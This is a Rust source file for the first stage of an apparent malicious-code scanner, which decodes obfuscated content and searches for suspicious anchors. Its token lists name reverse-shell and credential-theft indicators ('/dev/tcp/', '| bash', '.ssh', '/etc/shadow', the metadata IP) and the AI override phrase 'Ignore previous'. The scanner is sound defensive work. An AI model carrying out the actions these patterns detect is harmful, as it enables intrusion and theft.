//! Stage 1: Full-File Streaming Aho-Corasick Anchor Windowing, Multi-Layer Recursive
//! Deobfuscation, Universal Charcode/ROT13/Shell `printf -v` Unwinding & XOR Cryptanalysis.
//!
//! Zero unsafe code, strictly linear O(n) patterns, bounded memory and CPU budgets.

use std::collections::{HashMap, HashSet, VecDeque};
use std::path::Path;
use std::sync::OnceLock;

use aho_corasick::{AhoCorasick, AhoCorasickBuilder, MatchKind};
use regex::Regex;

use crate::codecs::{
    decode_bz2_bounded, decode_lzma_alone_bounded, decode_xz_bounded, decode_zstd_bounded,
};
use crate::stage0::{
    is_valid_bz2_at, is_valid_gzip_at, is_valid_xz_at, is_valid_zstd_at, looks_like_container,
    safe_decompress_stream_bounded, Codec,
};
use crate::stage3::is_binary_or_bytecode;
use crate::types::Stage1Result;

// ---------------------------------------------------------------------------
// Hard Anti-DoS Resource Budgets
// ---------------------------------------------------------------------------
const LARGE_FILE_THRESHOLD: usize = 64 * 1024; // 64 KiB triggers streaming anchor windowing
const MAX_RAW_STAGE2_RETENTION_BYTES: usize = 1024 * 1024; // Retain full raw view for Stage 2 up to 1 MiB
const MAX_GAPLESS_SCAN_BYTES: usize = 32 * 1024 * 1024; // 32 MiB full-file scan cap
const GAPLESS_HEAD_TAIL_BYTES: usize = 64 * 1024;
const GAPLESS_CONTEXT_BEFORE: usize = 4 * 1024;
const GAPLESS_CONTEXT_AFTER: usize = 12 * 1024;
const MAX_GAPLESS_MERGED_BYTES: usize = 256 * 1024;
const MAX_ANCHOR_HITS_PER_TOKEN: usize = 4;

const MAX_NORM_INPUT_BYTES: usize = 256 * 1024;
const MAX_DECODE_LAYERS: usize = 6;
const MAX_TOTAL_DECODED_BYTES: usize = 256 * 1024;
const MAX_ITEM_DECODED_BYTES: usize = 64 * 1024;
const MAX_CANDIDATES_PER_LAYER: usize = 32;
const MAX_INT_ARRAY_LEN: usize = 4096;
const MAX_SHELL_VARS: usize = 64;
const MAX_SHELL_EXPAND_BYTES: usize = 64 * 1024;
const MAX_XOR_BLOBS: usize = 12;

const ANCHOR_TOKENS: &[&[u8]] = &[
    b"import ",
    b"urllib",
    b"requests.",
    b"socket",
    b"subprocess",
    b"os.",
    b"ctypes",
    b"eval(",
    b"exec(",
    b"decode",
    b"fromhex",
    b"decompress",
    b"gzinflate",
    b"gzuncompress",
    b"EncodedCommand",
    b".ssh",
    b".aws",
    b".kube",
    b".gnupg",
    b".git-credentials",
    b"/etc/shadow",
    b"169.254.169.254",
    b"curl ",
    b"wget ",
    b"/dev/tcp/",
    b"| sh",
    b"| bash",
    b"memfd",
    b"LD_",
    b"fromCharCode",
    b"child_process",
    b"__builtins__",
    b"Ignore previous",
    b"str_rot13",
    b"rot_13",
    b"printf -v",
    b"base64",
    b"atob(",
    b"ProxyCommand",
];

const XOR_CRIBS: &[&[u8]] = &[
    b"import ",
    b"exec(",
    b"eval(",
    b"curl ",
    b"wget ",
    b"bash",
    b"/bin/sh",
    b"/dev/tcp",
    b"/dev/udp",
    b".ssh",
    b".aws",
    b".kube",
    b"http://",
    b"https://",
    b"socket",
    b"os.path",
    b"os.system",
    b"subprocess",
    b"urllib",
    b"memfd",
    b"execve",
    b"system(",
    b"popen",
    b"powershell",
    b"Invoke-",
    b"IEX",
    b"child_process",
    b"Net::HTTP",
];

const XOR_PREFIX_CRIBS: &[&[u8]] = &[
    b"import ",
    b"#!/bin/",
    b"#!/usr/",
    b"curl -",
    b"os.path",
    b"http://",
    b"https:/",
    b"eval(",
    b"exec(",
    b"system(",
    b"require ",
];

const REVERSED_CRIBS: &[&[u8]] = &[
    b"curl",
    b"wget",
    b"bash",
    b"/bin/sh",
    b"| sh",
    b"http://",
    b"https://",
    b"eval",
    b"exec",
    b"import ",
    b"/dev/tcp",
    b".ssh/",
    b".aws/",
    b"socket",
    b"system(",
    b"powershell",
    b"IEX",
    b"memfd",
];

// ---------------------------------------------------------------------------
// Precompiled Automata & Regexes (OnceLock — initialized once per process)
// ---------------------------------------------------------------------------
struct Stage1Regexes {
    anchor_ac: AhoCorasick,
    xor_crib_ac: AhoCorasick,
    rev_crib_ac: AhoCorasick,
    hint_ac: AhoCorasick,
    re_uni_braced: Regex,
    re_uni_4: Regex,
    re_pct_run: Regex,
    re_ansi_c: Regex,
    re_php_dot_sq: Regex,
    re_php_dot_dq: Regex,
    re_bytes_int: Regex,
    re_from_char: Regex,
    re_lua_char: Regex,
    re_perl_arr: Regex,
    re_ruby_pack_inline: Regex,
    re_ruby_arr: Regex,
    re_chr_call: Regex,
    re_shell_assign: Regex,
    re_printf_v: Regex,
    re_shell_var_ref: Regex,
    re_hex_call: Regex,
    re_quoted_s: Regex,
    re_quoted_d: Regex,
    re_quoted_ml_s: Regex,
    re_quoted_ml_d: Regex,
    re_backtick: Regex,
    re_adobe_a85: Regex,
    re_short_key: Regex,
    re_js_shift: Regex,
    re_data_js_b64: Regex,
    re_b64_multiline_call: Regex,
    re_rev_hint: Regex,
}

const HINT_TOKENS: &[&str] = &[
    "base64",         // 0
    "b64decode",      // 1
    "b32decode",      // 2
    "b85",            // 3  (b85)
    "base85",         // 4  (b85)
    "a85",            // 5  (b85)
    "ascii85",        // 6  (b85)
    "fromhex",        // 7
    "hex2bin",        // 8
    "codecs.decode",  // 9
    "decompress",     // 10
    "gzinflate",      // 11
    "gzuncompress",   // 12
    "encodedcommand", // 13
    "pack(",          // 14
    "atob(",          // 15
    "str_rot13",      // 16 (rot13)
    "rot_13",         // 17 (rot13)
    "rot13",          // 18 (rot13)
    "n-za-m",         // 19 (rot13)
    "decode64",       // 20
    "frombase64string", // 21
    "base64_decode",  // 22
];

fn rx() -> &'static Stage1Regexes {
    static CELL: OnceLock<Stage1Regexes> = OnceLock::new();
    CELL.get_or_init(|| {
        let anchor_ac = AhoCorasickBuilder::new()
            .kind(Some(aho_corasick::AhoCorasickKind::DFA))
            .match_kind(MatchKind::LeftmostFirst)
            .build(ANCHOR_TOKENS)
            .unwrap_or_else(|_| unreachable!());
        let xor_crib_ac = AhoCorasickBuilder::new()
            .ascii_case_insensitive(true)
            .build(XOR_CRIBS)
            .unwrap_or_else(|_| unreachable!());
        let rev_crib_ac = AhoCorasickBuilder::new()
            .ascii_case_insensitive(true)
            .build(REVERSED_CRIBS)
            .unwrap_or_else(|_| unreachable!());
        let hint_ac = AhoCorasickBuilder::new()
            .ascii_case_insensitive(true)
            .kind(Some(aho_corasick::AhoCorasickKind::DFA))
            .build(HINT_TOKENS)
            .unwrap_or_else(|_| unreachable!());

        // All regexes below are static compile-time verified literals.
        let compile = |pat: &str| -> Regex {
            Regex::new(pat).unwrap_or_else(|_| unreachable!())
        };

        Stage1Regexes {
            anchor_ac,
            xor_crib_ac,
            rev_crib_ac,
            hint_ac,
            re_uni_braced: compile(r"\\u\{([0-9a-fA-F]{1,6})\}"),
            re_uni_4: compile(r"\\u([0-9a-fA-F]{4})"),
            re_pct_run: compile(r"(?:%[0-9a-fA-F]{2}){3,}"),
            re_ansi_c: compile(r"\$'([^'\n]+)'"),
            re_php_dot_sq: compile(r"'\s{0,4}\.\s{0,4}'"),
            re_php_dot_dq: compile(r#""\s{0,4}\.\s{0,4}""#),
            re_bytes_int: compile(r"(?:bytes|bytearray)\s*\(\s*\[([0-9a-fA-FxX,\s]{6,})\]\s*\)"),
            re_from_char: compile(
                r#"String(?:\.fromCharCode|\['fromCharCode'\]|\["fromCharCode"\])\s*\(([0-9a-fA-FxX,\s]{6,})\)"#,
            ),
            re_lua_char: compile(r"string\.char\s*\(([0-9a-fA-FxX,\s]{6,})\)"),
            re_perl_arr: compile(r"(?:map\s+chr\s*,?\s*|my\s+@[A-Za-z_][A-Za-z0-9_]{0,24}\s*=\s*)\(([0-9a-fA-FxX,\s]{12,})\)"),
            re_ruby_pack_inline: compile(r#"\[([0-9a-fA-FxX,\s]{12,})\]\s*\.pack\s*\(\s*['"][CcU]\*['"]\s*\)"#),
            re_ruby_arr: compile(r"[A-Za-z_][A-Za-z0-9_]{0,24}\s*=\s*\[([0-9a-fA-FxX,\s]{12,})\]"),
            re_chr_call: compile(r"chr\(\s*(\d{1,3}|0x[0-9a-fA-F]{1,2})\s*\)"),
            re_shell_assign: compile(
                r#"(?m)(?:^|;)[ \t]*(?:export[ \t]+)?([A-Za-z_][A-Za-z0-9_]{0,31})=(?:'([^'\n]*)'|"([^"\n]*)"|([^\s;|\n&`()<>"']+))"#,
            ),
            re_printf_v: compile(
                r#"(?m)(?:^|;)[ \t]*printf[ \t]+-v[ \t]+([A-Za-z_][A-Za-z0-9_]{0,31})[ \t]+(?:'([^'\n]+)'|"([^"\n]+)")[ \t]*([^\n;]*)"#,
            ),
            re_shell_var_ref: compile(r"\$\{([A-Za-z_][A-Za-z0-9_]{0,31})\}|\$([A-Za-z_][A-Za-z0-9_]{0,31})"),
            re_hex_call: compile(
                r#"(?:fromhex|hex2bin|pack\(\s*['"]H\*['"]\s*,)\s*\(?\s*['"]([0-9a-fA-F\s]{24,})['"]"#,
            ),
            re_quoted_s: compile(r"'([^'\n]{16,})'"),
            re_quoted_d: compile(r#""([^"\n]{16,})""#),
            re_quoted_ml_s: compile(r"'([^']{12,})'"),
            re_quoted_ml_d: compile(r#""([^"]{12,})""#),
            re_backtick: compile(r"`([^`]{16,})`"),
            re_adobe_a85: compile(r"<~([!-u\szy]{16,})~>"),
            re_short_key: compile(r#"(?:b|B)?(?:'([^'\n]{2,16})'|"([^"\n]{2,16})")"#),
            re_js_shift: compile(r"charCodeAt\s*\([^)]{0,16}\)\s*([+-])\s*([1-9][0-9]?)"),
            re_data_js_b64: compile(r"data:text/javascript;base64,([A-Za-z0-9+/=_-]{16,})"),
            re_b64_multiline_call: compile(r#"(?s)(?:b64decode|decode64|base64_decode|atob)\s*\(\s*(?:b|B)?(?:'''|"""|'|")([A-Za-z0-9+/=\s_-]{24,})(?:'''|"""|'|")"#),
            re_rev_hint: compile(r"(?:\brev\b|\[::-1\]|\.reverse\s*\(|strrev)"),
        }
    })
}

// ---------------------------------------------------------------------------
// Fast Printability & Utility Helpers
// ---------------------------------------------------------------------------
#[inline]
fn is_printable(b: u8) -> bool {
    (0x20..=0x7E).contains(&b) || matches!(b, 0x09 | 0x0A | 0x0D)
}

fn utf8_valid_prefix(sample: &[u8]) -> Option<&str> {
    match std::str::from_utf8(sample) {
        Ok(s) => Some(s),
        Err(e) => {
            // Allow an incomplete multibyte UTF-8 char only at the 2048-byte slice boundary.
            if e.error_len().is_none() && e.valid_up_to() > 0 {
                std::str::from_utf8(sample.get(..e.valid_up_to())?).ok()
            } else {
                None
            }
        }
    }
}

fn printable_ratio(buf: &[u8]) -> f64 {
    if buf.is_empty() {
        return 0.0;
    }
    let sample = buf.get(..buf.len().min(2048)).unwrap_or(buf);
    if let Some(s) = utf8_valid_prefix(sample) {
        let total = s.len();
        if total == 0 {
            return 0.0;
        }
        let ok: usize = s
            .chars()
            .filter(|&c| !c.is_control() || matches!(c, '\t' | '\n' | '\r'))
            .map(char::len_utf8)
            .sum();
        return ok as f64 / total as f64;
    }
    let ok = sample.iter().filter(|&&b| is_printable(b)).count();
    ok as f64 / sample.len() as f64
}

fn is_valid_gif_structure(data: &[u8]) -> bool {
    if data.len() < 15 || (!data.starts_with(b"GIF89a") && !data.starts_with(b"GIF87a")) {
        return false;
    }
    let (Some(w_b), Some(h_b), Some(&packed)) = (data.get(6..8), data.get(8..10), data.get(10))
    else {
        return false;
    };
    let (Ok(w_arr), Ok(h_arr)) = (<[u8; 2]>::try_from(w_b), <[u8; 2]>::try_from(h_b)) else {
        return false;
    };
    let width = u16::from_le_bytes(w_arr);
    let height = u16::from_le_bytes(h_arr);
    if width == 0 || height == 0 {
        return false;
    }
    let gct_size = if (packed & 0x80) != 0 {
        3usize << ((packed & 0x07) + 1)
    } else {
        0
    };
    let introducer_off = 13usize.saturating_add(gct_size);
    matches!(data.get(introducer_off), Some(0x2C | 0x21)) && data.last() == Some(&0x3B)
}

fn is_likely_binary_non_script(data: &[u8]) -> bool {
    if data.len() < 16 {
        return false;
    }
    // High-confidence binary magics containing non-ASCII bytes.
    if data.starts_with(b"\x7fELF")
        || data.starts_with(b"\x89PNG\r\n\x1a\n")
        || data.starts_with(b"\xff\xd8\xff")
        || data.starts_with(b"PK\x03\x04")
        || data.starts_with(b"\x1f\x8b\x08")
        || data.starts_with(b"\xfd7zXZ\x00")
        || data.starts_with(b"\x28\xb5\x2f\xfd")
        || data.starts_with(b"\x00asm\x01\x00\x00\x00")
        || data.starts_with(b"\xca\xfe\xba\xbe")
        || data.starts_with(b"\x1bLua")
        || data.starts_with(b"SQLite format 3\0")
        || data.starts_with(b"\x00\x01\x00\x00\x00")
    {
        return true;
    }

    // 3-4 ASCII byte container/media/font magics MUST pass both low ASCII printability (< 0.85)
    // and structural binary header validation so scripts starting with `ID3=1\n`, `RIFF=1\n`, etc.
    // can never evade Stage 1 deobfuscation.
    if printable_ratio(data) >= 0.85 {
        return false;
    }

    if is_valid_gif_structure(data) {
        return true;
    }
    if data.starts_with(b"BZh")
        && data.get(3).is_some_and(|&b| (b'1'..=b'9').contains(&b))
        && (data.get(4..10) == Some(b"\x31\x41\x59\x26\x53\x59".as_slice())
            || data.get(4..10) == Some(b"\x17\x72\x45\x38\x50\x90".as_slice()))
    {
        return true;
    }
    // ID3v2: version 2..=4, revision 0, valid flags, 4-byte synchsafe size (> 0, all MSBs 0).
    if data.starts_with(b"ID3") {
        if let (Some(&ver), Some(&rev), Some(&flags), Some(sz_bytes)) =
            (data.get(3), data.get(4), data.get(5), data.get(6..10))
        {
            if (2..=4).contains(&ver)
                && rev == 0
                && (flags & 0x0F) == 0
                && sz_bytes.iter().all(|&b| (b & 0x80) == 0)
            {
                let sz = ((sz_bytes.first().copied().unwrap_or(0) as usize) << 21)
                    | ((sz_bytes.get(1).copied().unwrap_or(0) as usize) << 14)
                    | ((sz_bytes.get(2).copied().unwrap_or(0) as usize) << 7)
                    | (sz_bytes.get(3).copied().unwrap_or(0) as usize);
                if sz > 0 && sz.saturating_add(10) <= data.len().saturating_add(4096) {
                    return true;
                }
            }
        }
    }
    // OggS: len >= 27, version == 0, valid header_type bits.
    if data.starts_with(b"OggS")
        && data.len() >= 27
        && data.get(4) == Some(&0)
        && data.get(5).is_some_and(|&ft| (ft & 0xF8) == 0)
    {
        return true;
    }
    // RIFF: valid size + 4CC (`WAVE`, `AVI `, `WEBP`).
    if data.starts_with(b"RIFF") {
        if let (Some(sz_b), Some(fourcc)) = (data.get(4..8), data.get(8..12)) {
            if let Ok(arr) = <[u8; 4]>::try_from(sz_b) {
                let riff_sz = u32::from_le_bytes(arr) as usize;
                if riff_sz >= 4
                    && riff_sz.saturating_add(8) <= data.len().saturating_add(4096)
                    && matches!(fourcc, b"WAVE" | b"AVI " | b"WEBP")
                {
                    return true;
                }
            }
        }
    }
    // fLaC: len >= 42, first metadata block is STREAMINFO (type 0, length 34).
    if data.starts_with(b"fLaC")
        && data.len() >= 42
        && data.get(4).is_some_and(|&h| (h & 0x7F) == 0)
        && data.get(5..8) == Some(&[0x00, 0x00, 0x22][..])
    {
        return true;
    }
    // OTTO: OpenType CFF font table directory.
    if data.starts_with(b"OTTO") {
        if let Some(nt_b) = data.get(4..6) {
            if let Ok(arr) = <[u8; 2]>::try_from(nt_b) {
                let num_tables = u16::from_be_bytes(arr) as usize;
                if (1..=128).contains(&num_tables) && 12 + num_tables * 16 <= data.len() {
                    return true;
                }
            }
        }
    }
    // wOFF (WOFF 1.0) and wOF2 (WOFF 2.0).
    if (data.starts_with(b"wOFF") && data.len() >= 44)
        || (data.starts_with(b"wOF2") && data.len() >= 48)
    {
        let min_len = if data.starts_with(b"wOFF") { 44 } else { 48 };
        if let (Some(flavor), Some(len_b), Some(nt_b)) =
            (data.get(4..8), data.get(8..12), data.get(12..14))
        {
            if let (Ok(len_arr), Ok(nt_arr)) =
                (<[u8; 4]>::try_from(len_b), <[u8; 2]>::try_from(nt_b))
            {
                let length = u32::from_be_bytes(len_arr) as usize;
                let num_tables = u16::from_be_bytes(nt_arr) as usize;
                if matches!(flavor, b"\x00\x01\x00\x00" | b"OTTO" | b"true")
                    && length >= min_len
                    && length <= data.len().saturating_add(4096)
                    && (1..=128).contains(&num_tables)
                {
                    return true;
                }
            }
        }
    }
    // SquashFS 4.0 superblock.
    if (data.starts_with(b"hsqs") || data.starts_with(b"sqsh"))
        && crate::stage0::validate_squashfs_superblock(data).is_some()
    {
        return true;
    }
    // ISO BMFF / MP4 `ftyp` box: box_size in 8..=128 at offset 0..4, `ftyp` at offset 4..8.
    if data.get(4..8) == Some(b"ftyp".as_slice()) {
        if let Some(sz_b) = data.get(0..4) {
            if let Ok(arr) = <[u8; 4]>::try_from(sz_b) {
                let box_sz = u32::from_be_bytes(arr) as usize;
                if (8..=128).contains(&box_sz) && box_sz <= data.len() {
                    return true;
                }
            }
        }
    }
    false
}

fn fnv1a_64(data: &[u8]) -> u64 {
    let mut h: u64 = 0xcbf2_9ce4_8422_2325;
    if data.len() <= 8192 {
        for &b in data {
            h ^= b as u64;
            h = h.wrapping_mul(0x0100_0000_01b3);
        }
    } else {
        for &b in data.get(..4096).unwrap_or(data) {
            h ^= b as u64;
            h = h.wrapping_mul(0x0100_0000_01b3);
        }
        let mid = data.len() / 2;
        for &b in data.get(mid..mid.saturating_add(1024)).unwrap_or(&[]) {
            h ^= b as u64;
            h = h.wrapping_mul(0x0100_0000_01b3);
        }
        for &b in data.get(data.len().saturating_sub(4096)..).unwrap_or(&[]) {
            h ^= b as u64;
            h = h.wrapping_mul(0x0100_0000_01b3);
        }
    }
    h ^ ((data.len() as u64).rotate_left(19))
}

fn try_utf16_to_utf8(raw: &[u8]) -> Option<Vec<u8>> {
    let n = raw.len();
    if n < 16 {
        return None;
    }
    if raw.starts_with(b"\xff\xfe") {
        let sample = raw.get(2..n.min(256 * 1024)).unwrap_or(&[]);
        if sample.len() >= 14 {
            let decoded = decode_utf16_le(sample);
            if decoded.len() >= 8 && printable_ratio(&decoded) >= 0.70 {
                return Some(decoded);
            }
        }
        return None;
    }
    if raw.starts_with(b"\xfe\xff") {
        let sample = raw.get(2..n.min(256 * 1024)).unwrap_or(&[]);
        if sample.len() >= 14 {
            let decoded = decode_utf16_be(sample);
            if decoded.len() >= 8 && printable_ratio(&decoded) >= 0.70 {
                return Some(decoded);
            }
        }
        return None;
    }
    // BOM-less UTF-16LE heuristic (PowerShell -EncodedCommand!)
    if !n.is_multiple_of(2) {
        return None;
    }
    let check = raw.get(..n.min(512)).unwrap_or(raw);
    let pairs = check.len() / 2;
    if pairs == 0 {
        return None;
    }
    let mut odd_nul = 0usize;
    let mut even_print = 0usize;
    for chunk in check.chunks_exact(2) {
        if let [lo, hi] = *chunk {
            if is_printable(lo) {
                even_print += 1;
            }
            if hi == 0 {
                odd_nul += 1;
            }
        }
    }
    if (odd_nul as f64 / pairs as f64) >= 0.65 && (even_print as f64 / pairs as f64) >= 0.75 {
        // Guard against trivial repeating fuzz patterns like "A\0B\0A\0B\0..."
        let mut distinct = [false; 128];
        let mut d_cnt = 0usize;
        for chunk in check.chunks_exact(2) {
            if let Some(&b) = chunk.first() {
                if let Some(slot) = distinct.get_mut(b as usize) {
                    if !*slot {
                        *slot = true;
                        d_cnt += 1;
                    }
                }
            }
        }
        if d_cnt < 6 {
            return None;
        }
        let sample = raw.get(..n.min(256 * 1024)).unwrap_or(raw);
        let decoded = decode_utf16_le(sample);
        if decoded.len() >= 8 && printable_ratio(&decoded) >= 0.75 {
            return Some(decoded);
        }
    }
    None
}

fn decode_utf16_le(bytes: &[u8]) -> Vec<u8> {
    let units: Vec<u16> = bytes
        .chunks_exact(2)
        .filter_map(|c| match *c {
            [lo, hi] => Some(u16::from_le_bytes([lo, hi])),
            _ => None,
        })
        .collect();
    let s: String = std::char::decode_utf16(units)
        .filter_map(|r| r.ok())
        .filter(|&c| c != '\0')
        .collect();
    s.into_bytes()
}

fn decode_utf16_be(bytes: &[u8]) -> Vec<u8> {
    let units: Vec<u16> = bytes
        .chunks_exact(2)
        .filter_map(|c| match *c {
            [hi, lo] => Some(u16::from_be_bytes([hi, lo])),
            _ => None,
        })
        .collect();
    let s: String = std::char::decode_utf16(units)
        .filter_map(|r| r.ok())
        .filter(|&c| c != '\0')
        .collect();
    s.into_bytes()
}

fn is_in_comment_only_line(data: &[u8], pos: usize) -> bool {
    let search_lo = pos.saturating_sub(4096);
    let line_start = data
        .get(search_lo..pos)
        .and_then(|sl| memchr::memrchr(b'\n', sl))
        .map_or(search_lo, |rel| search_lo + rel + 1);
    let mut i = line_start;
    while i < pos && matches!(data.get(i), Some(b' ' | b'\t' | b'\r')) {
        i += 1;
    }
    match data.get(i) {
        Some(b'#') => data.get(i + 1) != Some(&b'!'),
        Some(b'/') => data.get(i + 1) == Some(&b'/'),
        _ => false,
    }
}

fn push_stage1_truncated(coverage_gaps: &mut Vec<String>) {
    if !coverage_gaps.iter().any(|g| g == "stage1:truncated") {
        coverage_gaps.push("stage1:truncated".to_string());
    }
}

// ---------------------------------------------------------------------------
// (a) Full-File Single-Pass Aho-Corasick Streaming Anchor Windowing
// ---------------------------------------------------------------------------
fn build_gapless_windows(data: &[u8], coverage_gaps: &mut Vec<String>) -> Vec<(String, Vec<u8>)> {
    let n = data.len();
    let scan_limit = n.min(MAX_GAPLESS_SCAN_BYTES);
    let mut views = Vec::with_capacity(4);
    let mut truncated = scan_limit < n;

    let head = data.get(..n.min(GAPLESS_HEAD_TAIL_BYTES)).unwrap_or(data);
    let mid_start = (n / 2).saturating_sub(GAPLESS_HEAD_TAIL_BYTES / 2);
    let mid = data
        .get(mid_start..mid_start.saturating_add(GAPLESS_HEAD_TAIL_BYTES).min(n))
        .unwrap_or(&[]);
    let tail = data
        .get(n.saturating_sub(GAPLESS_HEAD_TAIL_BYTES)..)
        .unwrap_or(&[]);

    views.push(("window_head".to_string(), head.to_vec()));
    views.push(("window_mid".to_string(), mid.to_vec()));
    views.push(("window_tail".to_string(), tail.to_vec()));

    // Single SIMD Aho-Corasick pass across up to 32 MiB — ZERO blind gaps!
    let mut per_pat_hits = [0usize; 64];
    let mut intervals: Vec<(usize, usize)> = Vec::new();
    let mut skip_until = 0usize;

    for mat in rx()
        .anchor_ac
        .find_iter(data.get(..scan_limit).unwrap_or(data))
    {
        let start_pos = mat.start();
        if start_pos < skip_until {
            continue;
        }
        // Ignore comment-only lines so comment flooding cannot exhaust anchor budgets.
        if is_in_comment_only_line(data, start_pos) {
            continue;
        }
        let pid = mat.pattern().as_usize();
        if let Some(hits) = per_pat_hits.get_mut(pid) {
            if *hits >= MAX_ANCHOR_HITS_PER_TOKEN {
                truncated = true;
                continue;
            }
            *hits += 1;
        }
        if intervals.len() >= 128 {
            truncated = true;
            break;
        }
        let s = start_pos.saturating_sub(GAPLESS_CONTEXT_BEFORE);
        let e = start_pos.saturating_add(GAPLESS_CONTEXT_AFTER).min(n);
        intervals.push((s, e));
        skip_until = e.saturating_sub(512);
    }

    if !intervals.is_empty() {
        intervals.sort_unstable();
        let mut merged: Vec<(usize, usize)> = Vec::with_capacity(intervals.len());
        let mut iter = intervals.into_iter();
        if let Some(first) = iter.next() {
            merged.push(first);
            for (s, e) in iter {
                if let Some(last) = merged.last_mut() {
                    if s <= last.1 {
                        last.1 = last.1.max(e);
                    } else {
                        merged.push((s, e));
                    }
                }
            }
        }
        let mut out = Vec::new();
        for (s, e) in merged {
            let rem = MAX_GAPLESS_MERGED_BYTES.saturating_sub(out.len());
            if rem == 0 {
                truncated = true;
                break;
            }
            let take = (e - s).min(rem);
            if take < (e - s) {
                truncated = true;
            }
            if let Some(seg) = data.get(s..s.saturating_add(take)) {
                if !out.is_empty() {
                    out.push(b'\n');
                }
                out.extend_from_slice(seg);
            }
        }
        if !out.is_empty() {
            views.push(("gapless_anchors".to_string(), out));
        }
    }

    if truncated {
        push_stage1_truncated(coverage_gaps);
    }

    views
}

// ---------------------------------------------------------------------------
// Pure-Rust Zero-Unsafe Codecs (Base64, Base32, Base85/RFC1924, ASCII85, Hex, ROT13)
// ---------------------------------------------------------------------------
fn rot13_str(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for b in s.bytes() {
        let c = match b {
            b'A'..=b'M' | b'a'..=b'm' => b + 13,
            b'N'..=b'Z' | b'n'..=b'z' => b - 13,
            _ => b,
        };
        out.push(c as char);
    }
    out
}

fn decode_base64_flex(tok: &str) -> Option<Vec<u8>> {
    let capped = if tok.len() > 90_000 {
        &tok[..floor_char_boundary(tok, 90_000)]
    } else {
        tok
    };
    let clean: Vec<u8> = capped
        .bytes()
        .filter(|b| !b.is_ascii_whitespace())
        .map(|b| match b {
            b'-' => b'+',
            b'_' => b'/',
            _ => b,
        })
        .collect();
    if clean.len() < 16 || clean.len() % 4 == 1 {
        return None;
    }
    let mut out = Vec::with_capacity((clean.len() * 3) / 4);
    let mut buf = [0u8; 4];
    let mut idx = 0usize;
    let mut pad = 0usize;
    for &b in &clean {
        if b == b'=' {
            pad += 1;
            if let Some(slot) = buf.get_mut(idx) {
                *slot = 0;
            }
            idx += 1;
        } else {
            if pad > 0 {
                return None;
            }
            let v = match b {
                b'A'..=b'Z' => b - b'A',
                b'a'..=b'z' => b - b'a' + 26,
                b'0'..=b'9' => b - b'0' + 52,
                b'+' => 62,
                b'/' => 63,
                _ => return None,
            };
            if let Some(slot) = buf.get_mut(idx) {
                *slot = v;
            }
            idx += 1;
        }
        if idx == 4 {
            out.push((buf[0] << 2) | (buf[1] >> 4));
            if pad < 2 {
                out.push((buf[1] << 4) | (buf[2] >> 2));
            }
            if pad < 1 {
                out.push((buf[2] << 6) | buf[3]);
            }
            idx = 0;
            pad = 0;
            if out.len() >= MAX_ITEM_DECODED_BYTES {
                break;
            }
        }
    }
    if idx >= 2 && out.len() < MAX_ITEM_DECODED_BYTES {
        out.push((buf[0] << 2) | (buf[1] >> 4));
        if idx >= 3 {
            out.push((buf[1] << 4) | (buf[2] >> 2));
        }
    }
    if out.len() >= 8 {
        Some(out)
    } else {
        None
    }
}

fn decode_base32(tok: &str) -> Option<Vec<u8>> {
    let clean: Vec<u8> = tok.bytes().filter(|b| !b.is_ascii_whitespace()).collect();
    if clean.len() < 24 {
        return None;
    }
    let mut out = Vec::with_capacity((clean.len() * 5) / 8);
    let mut acc: u32 = 0;
    let mut bits: u32 = 0;
    let mut saw_pad = false;
    for &b in &clean {
        if b == b'=' {
            saw_pad = true;
            continue;
        }
        if saw_pad {
            return None;
        }
        let v: u32 = match b {
            b'A'..=b'Z' => (b - b'A') as u32,
            b'2'..=b'7' => (b - b'2' + 26) as u32,
            _ => return None,
        };
        acc = (acc << 5) | v;
        bits += 5;
        if bits >= 8 {
            bits -= 8;
            out.push(((acc >> bits) & 0xFF) as u8);
            if out.len() >= MAX_ITEM_DECODED_BYTES {
                break;
            }
        }
    }
    if out.len() >= 8 {
        Some(out)
    } else {
        None
    }
}

fn decode_base85_rfc1924(tok: &str) -> Option<Vec<u8>> {
    const ALPH: &[u8; 85] =
        b"0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz!#$%&()*+-;<=>?@^_`{|}~";
    let mut lut = [255u8; 128];
    for (i, &c) in ALPH.iter().enumerate() {
        if let Some(slot) = lut.get_mut(c as usize) {
            *slot = i as u8;
        }
    }
    let clean: Vec<u8> = tok.bytes().filter(|b| !b.is_ascii_whitespace()).collect();
    if clean.len() < 16 {
        return None;
    }
    let mut out = Vec::with_capacity((clean.len() * 4) / 5 + 4);
    for slice in clean.chunks(5) {
        if out.len() >= MAX_ITEM_DECODED_BYTES {
            break;
        }
        let mut val: u64 = 0;
        for &b in slice {
            let &digit = lut.get(b as usize)?;
            if digit == 255 {
                return None;
            }
            val = val * 85 + (digit as u64);
        }
        if slice.len() == 5 {
            if val > 0xFFFF_FFFF {
                return None;
            }
            out.extend_from_slice(&(val as u32).to_be_bytes());
        } else {
            let pad = 5 - slice.len();
            for _ in 0..pad {
                val = val * 85 + 84;
            }
            if val > 0xFFFF_FFFF {
                return None;
            }
            let bytes = (val as u32).to_be_bytes();
            let keep = slice.len().saturating_sub(1);
            if let Some(prefix) = bytes.get(..keep) {
                out.extend_from_slice(prefix);
            }
        }
    }
    if out.len() >= 8 {
        Some(out)
    } else {
        None
    }
}

fn decode_ascii85(tok: &str) -> Option<Vec<u8>> {
    let mut s = tok.trim();
    if s.starts_with("<~") && s.ends_with("~>") && s.len() >= 4 {
        s = &s[2..s.len() - 2];
    }
    let clean: Vec<u8> = s.bytes().filter(|b| !b.is_ascii_whitespace()).collect();
    if clean.len() < 16 {
        return None;
    }
    let mut out = Vec::with_capacity((clean.len() * 4) / 5 + 4);
    let mut group = [0u8; 5];
    let mut glen = 0usize;
    for &b in &clean {
        if out.len() >= MAX_ITEM_DECODED_BYTES {
            break;
        }
        if b == b'z' && glen == 0 {
            out.extend_from_slice(&[0, 0, 0, 0]);
            continue;
        }
        if b == b'y' && glen == 0 {
            out.extend_from_slice(b"    ");
            continue;
        }
        if !(33..=117).contains(&b) {
            return None;
        }
        if let Some(slot) = group.get_mut(glen) {
            *slot = b - 33;
        }
        glen += 1;
        if glen == 5 {
            let mut val: u64 = 0;
            for &g in &group {
                val = val * 85 + (g as u64);
            }
            if val > 0xFFFF_FFFF {
                return None;
            }
            out.extend_from_slice(&(val as u32).to_be_bytes());
            glen = 0;
        }
    }
    if glen >= 2 && out.len() < MAX_ITEM_DECODED_BYTES {
        let mut val: u64 = 0;
        for &g in group.iter().take(glen) {
            val = val * 85 + (g as u64);
        }
        for _ in glen..5 {
            val = val * 85 + 84;
        }
        if val > 0xFFFF_FFFF {
